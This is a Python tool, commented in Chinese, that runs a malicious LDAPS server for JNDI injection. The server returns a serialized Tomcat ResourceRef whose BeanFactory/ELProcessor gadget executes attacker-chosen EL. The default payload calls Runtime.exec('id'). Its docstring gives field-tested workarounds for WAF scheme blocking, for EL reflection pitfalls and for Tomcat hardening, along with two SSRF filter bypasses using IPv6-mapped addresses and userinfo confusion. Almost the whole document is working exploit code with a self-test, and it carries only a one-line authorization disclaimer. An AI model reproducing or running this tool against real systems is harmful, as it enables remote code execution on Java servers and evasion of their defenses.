#!/usr/bin/env python3
"""jndi_ref —— JNDI/LDAP 注入点：返回可触发本地 gadget 的 Reference。

【触发条件（只看观察到的形状）】
  · 应用让你填一个 `ldap://` / `ldaps://` / `rmi://` 地址，服务端会去连
    （目录集成、SSO、配置中心、日志/JNDI 查找…）；
  · 常见于 Java 栈：报错里出现 `javax.naming`、`InitialContext`、`NamingException`、
    `org.apache.naming`、`com.sun.jndi.ldap`；
  · 平台提示里出现「注意应用如何处理你可控的 LDAP/JNDI 地址」「BeanFactory」之类。

【四个必须知道的坑（都是实测踩出来的）】

  1) **scheme 常被拉黑，只能走 ldaps**。WAF 常见规则是直接拒 `ldap://`，
     于是你必须提供 **TLS**：纯 LDAP 服务器会在 ClientHello 阶段被对端直接 reset，
     表现为 `SocketException: Connection reset`，很容易误判成「网络不通」。
     本工具 `--tls` 是默认行为，`--plain` 只用于本地验证编码。

  2) **Reference 的 RefAddr 必须编码成 `javaReferenceAddress`**。直接写
     `forceString="..."` 这种自定义属性名会被 `com.sun.jndi.ldap.Obj` 整个忽略，
     表现为 lookup「成功」但工厂从不被调用。正确格式：
         javaReferenceAddress: #<位置>#<RefAddr类型>#<内容>

  3) **BeanFactory 只认 `ResourceRef`，不认 `Reference`**。LDAP 解码普通属性
     只能得到 `javax.naming.Reference`，而 Tomcat 的
     `org.apache.naming.factory.BeanFactory` 第一行就是 `if (obj instanceof ResourceRef)`。
     判据：返回普通 Reference 时列目录/读文件都正常，但 eval 不执行、lookup 返回 null。
     解法是走 `javaSerializedData` 投递一个**序列化的 ResourceRef**
     （本工具内置模板，按占位符替换 EL 即可，不需要本地有 Tomcat jar）。

  4) **EL 在静态类型上找方法**。`''.getClass().forName('java.lang.Runtime').getRuntime()`
     会报 `MethodNotFoundException: class java.lang.Class.getRuntime()` ——
     因为解析器在 `Class` 类型上找 `getRuntime`。要改成反射调用：
         ''.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null).exec('id')
     另一个坑：新版 Tomcat 移除了 `forceString`（安全加固），旧 payload 会报
     `No set method found for property [...]` / `Could not create resource instance`。

【顺带：SSRF 侧的两个绕过】
  · 私网主机被 SSRF 过滤器拦时，试 `ldaps://[::ffff:10.0.0.5]:636/` —— IPv6
    映射写法常绕过「解析后判私网」的正则。
  · 主机白名单只做子串匹配时，`http://allow-host@内网IP:port/` 可以让检查看到
    白名单域名、而客户端连到内网 IP（userinfo 混淆）。

用法:
  # 起服务（默认 TLS，自签证书）
  jndi_ref.py serve --port 636 --cert c.pem --key k.pem \\
      --expr "''.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null).exec('id')"

  # EL 从文件热读（改 payload 不用重启）
  jndi_ref.py serve --port 636 --cert c.pem --key k.pem --expr-file /tmp/el.txt

  # 两种投递形态
  --mode serialized   (默认) 投递序列化 ResourceRef，走 BeanFactory
  --mode attrs               投递普通 Reference（老 JDK / 自定义 ObjectFactory）

  # 本地验证编码（不 TLS，配一个本地 Java JNDI 客户端）
  jndi_ref.py serve --port 1389 --plain --cert x --key x --mode attrs

  jndi_ref.py --selftest

退出码: 0 成功 / 1 参数或自检失败
仅用于已授权测试。
"""
from __future__ import annotations

import argparse
import base64
import os
import socket
import ssl
import sys
import threading
import time

# 序列化好的 org.apache.naming.ResourceRef（factory=BeanFactory, forceString=x=eval）
# 中间那段 ELHERE_... 是占位符：替换它并改写前面的 2 字节长度即可，无需本地 Tomcat jar。
_REF_TEMPLATE_B64 = (
    "rO0ABXNyAB1vcmcuYXBhY2hlLm5hbWluZy5SZXNvdXJjZVJlZgAAAAAAAAABAgAAeHIAHW9yZy5hcGFj"
    "aGUubmFtaW5nLkFic3RyYWN0UmVmAAAAAAAAAAECAAB4cgAWamF2YXgubmFtaW5nLlJlZmVyZW5jZejG"
    "nqKo6Y0JAgAETAAFYWRkcnN0ABJMamF2YS91dGlsL1ZlY3RvcjtMAAxjbGFzc0ZhY3Rvcnl0ABJMamF2"
    "YS9sYW5nL1N0cmluZztMABRjbGFzc0ZhY3RvcnlMb2NhdGlvbnEAfgAETAAJY2xhc3NOYW1lcQB+AAR4"
    "cHNyABBqYXZhLnV0aWwuVmVjdG9y2Zd9W4A7rwEDAANJABFjYXBhY2l0eUluY3JlbWVudEkADGVsZW1l"
    "bnRDb3VudFsAC2VsZW1lbnREYXRhdAATW0xqYXZhL2xhbmcvT2JqZWN0O3hwAAAAAAAAAAJ1cgATW0xq"
    "YXZhLmxhbmcuT2JqZWN0O5DOWJ8QcylsAgAAeHAAAAAKc3IAGmphdmF4Lm5hbWluZy5TdHJpbmdSZWZB"
    "ZGRyhEv0POER3MkCAAFMAAhjb250ZW50c3EAfgAEeHIAFGphdmF4Lm5hbWluZy5SZWZBZGRy66AHmgI4"
    "r0oCAAFMAAhhZGRyVHlwZXEAfgAEeHB0AAtmb3JjZVN0cmluZ3QABng9ZXZhbHNxAH4AC3QAAXh0ADlF"
    "TEhFUkVfMDEyMzQ1Njc4OV9FTEhFUkVfMDEyMzQ1Njc4OV9FTEhFUkVfMDEyMzQ1Njc4OV9FTkRwcHBw"
    "cHBwcHh0ACVvcmcuYXBhY2hlLm5hbWluZy5mYWN0b3J5LkJlYW5GYWN0b3J5cHQAFGphdmF4LmVsLkVM"
    "UHJvY2Vzc29y"
)
_PLACEHOLDER = b"ELHERE_0123456789_ELHERE_0123456789_ELHERE_0123456789_END"

# 默认 EL：执行 id 并把结果写进异常/文件（改这里或 --expr 覆盖）
DEFAULT_EL = (
    "''.getClass().forName('java.lang.Runtime').getMethod('getRuntime')"
    ".invoke(null).exec('id')"
)


def build_resource_ref(el: str) -> bytes:
    """把 EL 塞进序列化 ResourceRef 模板，返回可直接投进 javaSerializedData 的字节。"""
    raw = base64.b64decode(_REF_TEMPLATE_B64)
    i = raw.find(_PLACEHOLDER)
    if i < 0:
        raise ValueError("模板里找不到占位符，模板被改动过？")
    body = el.encode("utf-8")
    if len(body) > 65535:
        raise ValueError("EL 太长（>65535 字节）")
    # TC_STRING 的长度是 2 字节大端，紧挨着占位符之前
    return raw[:i - 2] + len(body).to_bytes(2, "big") + body + raw[i + len(_PLACEHOLDER):]


# ---------------------------------------------------------------- BER/LDAP
def ber_len(n: int) -> bytes:
    if n < 128:
        return bytes([n])
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(b)]) + b


def tlv(tag: int, val: bytes) -> bytes:
    return bytes([tag]) + ber_len(len(val)) + val


def attr(name: str, values) -> bytes:
    """LDAP PartialAttribute ::= SEQUENCE { type, SET OF value }（value 可为 bytes）"""
    inner = b"".join(tlv(0x04, v if isinstance(v, bytes) else str(v).encode())
                     for v in values)
    return tlv(0x30, tlv(0x04, name.encode()) + tlv(0x31, inner))


def int_bytes(n: int) -> bytes:
    if n == 0:
        return b"\x00"
    out = []
    while n:
        out.append(n & 0xFF)
        n >>= 8
    return bytes(reversed(out))


def bind_resp(msgid: int) -> bytes:
    body = tlv(0x61, tlv(0x0A, b"\x00") + tlv(0x04, b"") + tlv(0x04, b""))
    return tlv(0x30, tlv(0x02, int_bytes(msgid)) + body)


def search_done(msgid: int) -> bytes:
    body = tlv(0x65, tlv(0x0A, b"\x00") + tlv(0x04, b"") + tlv(0x04, b""))
    return tlv(0x30, tlv(0x02, int_bytes(msgid)) + body)


def search_entry(msgid: int, dn: str, attributes: list[tuple[str, list]]) -> bytes:
    attrs = b"".join(attr(n, v) for n, v in attributes)
    entry = tlv(0x64, tlv(0x04, dn.encode()) + tlv(0x30, attrs))
    return tlv(0x30, tlv(0x02, int_bytes(msgid)) + entry)


def attrs_plain_reference(el: str, prop: str = "x",
                          bean: str = "javax.el.ELProcessor",
                          factory: str = "org.apache.naming.factory.BeanFactory"):
    """普通 Reference 形态：RefAddr 必须编码进 javaReferenceAddress。"""
    return [
        ("objectClass", ["javaNamingReference"]),
        ("javaClassName", [bean]),
        ("javaFactory", [factory]),
        ("javaReferenceAddress", [f"#0#forceString#{prop}=eval", f"#1#{prop}#{el}"]),
    ]


def attrs_serialized(el: str, bean_class: str = "org.apache.naming.ResourceRef"):
    """序列化 ResourceRef 形态：BeanFactory 只认这个。"""
    return [
        ("objectClass", ["javaNamingReference"]),
        ("javaClassName", [bean_class]),
        ("javaSerializedData", [build_resource_ref(el)]),
    ]


def parse_msg(data: bytes) -> tuple[int, int | None, str]:
    """返回 (messageID, protocolOpTag, baseObjectDN)。"""
    try:
        i = 1
        first = data[i]
        i += 1 + (first & 0x7F) if first & 0x80 else 1
        if data[i] != 0x02:
            return 1, None, ""
        ln = data[i + 1]
        mid = int.from_bytes(data[i + 2:i + 2 + ln], "big") or 1
        i += 2 + ln
        op = data[i]
        dn = ""
        if op == 0x63:                      # searchRequest
            i += 1
            ln = data[i]
            i += 1
            if ln & 0x80:
                i += (ln & 0x7F) - 1
            if data[i] == 0x04:
                l2 = data[i + 1]
                dn = data[i + 2:i + 2 + l2].decode("utf-8", "replace")
        return mid, op, dn
    except Exception:  # noqa: BLE001
        return 1, None, ""


class Server:
    def __init__(self, port: int, cert: str, key: str, *, expr: str = "",
                 expr_file: str = "", logpath: str = "/tmp/jndi_ref.log",
                 mode: str = "serialized", plain: bool = False,
                 allow_old_tls: bool = False):
        self.port = port
        self.expr = expr
        self.expr_file = expr_file
        self.logpath = logpath
        self.mode = mode
        self.plain = plain
        self.ctx = None
        if not plain:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            ctx.load_cert_chain(cert, key)
            if allow_old_tls:
                try:
                    ctx.minimum_version = ssl.TLSVersion.TLSv1
                except Exception:  # noqa: BLE001
                    pass
            self.ctx = ctx
        self.sock = socket.socket()
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind(("0.0.0.0", port))
        self.sock.listen(16)

    def log(self, msg: str) -> None:
        line = f"{time.strftime('%H:%M:%S')} {msg}"
        print(line, flush=True)
        try:
            with open(self.logpath, "a", encoding="utf-8") as f:
                f.write(line + "\n")
        except Exception:  # noqa: BLE001
            pass

    def current_expr(self) -> str:
        if self.expr_file:
            try:
                with open(self.expr_file, encoding="utf-8") as f:
                    return f.read().strip() or self.expr
            except Exception:  # noqa: BLE001
                return self.expr
        return self.expr

    def handle(self, raw) -> None:
        if self.plain:
            self.log(f"plain conn from {raw.getpeername()}")
            self._serve(raw)
            return
        try:
            conn = self.ctx.wrap_socket(raw, server_side=True)
        except Exception as e:  # noqa: BLE001
            self.log(f"TLS 失败: {type(e).__name__}: {e}")
            try:
                raw.close()
            except Exception:  # noqa: BLE001
                pass
            return
        self.log("TLS OK")
        self._serve(conn)

    def _serve(self, conn) -> None:
        try:
            for _ in range(8):
                data = conn.recv(8192)
                if not data:
                    break
                mid, op, dn = parse_msg(data)
                self.log(f"recv {len(data)}B msgid={mid} op=0x{(op or 0):02x} dn={dn!r}")
                if op == 0x63:
                    expr = self.current_expr()
                    self.log(f"  expr={expr[:150]}")
                    attrs = (attrs_serialized(expr) if self.mode == "serialized"
                             else attrs_plain_reference(expr))
                    base = dn or "cn=x"
                    conn.sendall(search_entry(mid, base, attrs))
                    conn.sendall(search_done(mid))
                    self.log(f"  -> entry({self.mode}) + done")
                elif op == 0x60:
                    conn.sendall(bind_resp(mid))
                    self.log("  -> bindResponse(success)")
                elif op == 0x42:
                    self.log("  -> unbind")
                    break
                else:
                    conn.sendall(bind_resp(mid))
        except Exception as e:  # noqa: BLE001
            self.log(f"会话异常: {type(e).__name__}: {e}")
        finally:
            try:
                conn.close()
            except Exception:  # noqa: BLE001
                pass

    def serve_forever(self) -> None:
        proto = "LDAP(plain)" if self.plain else "LDAPS"
        self.log(f"{proto} listening 0.0.0.0:{self.port} mode={self.mode}")
        while True:
            try:
                raw, _ = self.sock.accept()
                threading.Thread(target=self.handle, args=(raw,), daemon=True).start()
            except Exception as e:  # noqa: BLE001
                self.log(f"accept 异常: {e}")
                time.sleep(0.2)


# ---------------------------------------------------------------- 自测
def _selftest() -> int:
    fails = 0

    def chk(name, cond, extra=""):
        nonlocal fails
        print(f"[{'PASS' if cond else 'FAIL'}] {name}{(' ' + str(extra)) if extra else ''}")
        if not cond:
            fails += 1

    # 1) 序列化模板替换
    blob = build_resource_ref("1+1")
    chk("序列化模板可构建", isinstance(blob, bytes) and len(blob) > 400, len(blob))
    chk("序列化流魔数正确", blob[:4] == b"\xac\xed\x00\x05")
    chk("含 forceString=x=eval", b"x=eval" in blob)
    chk("含 BeanFactory", b"BeanFactory" in blob)
    chk("EL 已替换", b"1+1" in blob and _PLACEHOLDER not in blob)
    long_el = "A" * 5000
    chk("超长 EL 可变长处理", len(build_resource_ref(long_el)) > len(blob) + 4900)

    # 2) BER 结构
    enc = attrs_serialized("x")
    chk("serialized 形态含 javaSerializedData",
        any(n == "javaSerializedData" for n, _ in enc))
    enc2 = attrs_plain_reference("EL")
    chk("attrs 形态用 javaReferenceAddress",
        any(n == "javaReferenceAddress" for n, _ in enc2))
    chk("RefAddr 编码为 #pos#type#content",
        enc2[3][1][0] == "#0#forceString#x=eval" and enc2[3][1][1] == "#1#x#EL")
    # 自定义属性名是错的写法，确认我们没这么写
    chk("未使用会被忽略的自定义属性名",
        not any(n in ("forceString", "pwn", "x") for n, _ in enc2))

    b = bind_resp(7)
    chk("bindResponse 结构", b[0] == 0x30 and b[2] == 0x02 and 0x61 in b)
    d = search_done(8)
    chk("searchResDone 结构", d[0] == 0x30 and 0x65 in d)
    e = search_entry(9, "cn=x", enc2)
    chk("searchResEntry 结构", e[0] == 0x30 and 0x64 in e)

    # 3) 请求解析
    # 构造一个 searchRequest: SEQUENCE{ INTEGER 2, [3]{ OCTET STRING "cn=x" } }
    req = tlv(0x30, tlv(0x02, b"\x02") + tlv(0x63, tlv(0x04, b"cn=x")))
    mid, op, dn = parse_msg(req)
    chk("解析 messageID", mid == 2, mid)
    chk("解析 protocolOp=search", op == 0x63, hex(op or 0))
    chk("解析 baseObject DN", dn == "cn=x", dn)
    mid2, op2, _ = parse_msg(tlv(0x30, tlv(0x02, b"\x01") + tlv(0x60, tlv(0x02, b"\x03"))))
    chk("解析 bindRequest", op2 == 0x60, hex(op2 or 0))

    # 4) 真起一个明文服务，用裸 socket 跑一次 bind+search
    import tempfile
    import random
    td = tempfile.mkdtemp()
    port = random.randint(20000, 40000)
    srv = Server(port, "", "", expr="id", plain=True, mode="attrs",
                 logpath=os.path.join(td, "l.log"))
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    time.sleep(0.4)
    ok = False
    try:
        c = socket.create_connection(("127.0.0.1", port), timeout=5)
        c.sendall(tlv(0x30, tlv(0x02, b"\x01") + tlv(0x60, tlv(0x02, b"\x03"))))
        r1 = c.recv(4096)
        c.sendall(req)
        # 服务端会把连接保留着等更多消息，这里不能一直 recv 到 EOF：
        # 收够 searchResDone(0x65) 或短超时就停。
        buf = b""
        c.settimeout(1.0)
        for _ in range(6):
            try:
                chunk = c.recv(8192)
            except socket.timeout:
                break
            if not chunk:
                break
            buf += chunk
            if b"\x65" in buf and b"javaReferenceAddress" in buf:
                break
        c.close()
        ok = (r1 and 0x61 in r1 and b"javaReferenceAddress" in buf
              and b"forceString" in buf)
    except Exception as e:  # noqa: BLE001
        print("   socket 测试异常:", e)
    chk("明文服务能完成 bind+search 并回 Reference", ok)
    try:
        srv.sock.close()
    except Exception:  # noqa: BLE001
        pass

    print(f"\n{'全部通过' if not fails else f'{fails} 项失败'}")
    return 0 if not fails else 1


def main(argv: list[str]) -> int:
    if "--selftest" in argv:
        return _selftest()
    ap = argparse.ArgumentParser(prog="jndi_ref", description="JNDI/LDAP Reference 注入服务")
    sub = ap.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("serve")
    p.add_argument("--port", type=int, default=636)
    p.add_argument("--cert", default="")
    p.add_argument("--key", default="")
    p.add_argument("--expr", default=DEFAULT_EL)
    p.add_argument("--expr-file", default="", help="从文件热读 EL，改 payload 不用重启")
    p.add_argument("--mode", choices=["serialized", "attrs"], default="serialized",
                   help="serialized=ResourceRef 走 BeanFactory（默认）；attrs=普通 Reference")
    p.add_argument("--plain", action="store_true", help="明文 LDAP，仅本地验证编码用")
    p.add_argument("--old-tls", action="store_true", help="允许 TLS1.0/1.1（老 JDK）")
    p.add_argument("--log", default="/tmp/jndi_ref.log")
    a = ap.parse_args(argv)

    if not a.plain and (not a.cert or not a.key):
        print("TLS 模式需要 --cert / --key（自签即可：openssl req -x509 -newkey rsa:2048 "
              "-keyout k.pem -out c.pem -days 2 -nodes -subj /CN=partner-directory）",
              file=sys.stderr)
        return 1
    srv = Server(a.port, a.cert, a.key, expr=a.expr, expr_file=a.expr_file,
                 logpath=a.log, mode=a.mode, plain=a.plain, allow_old_tls=a.old_tls)
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        print("\n[stop]")
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
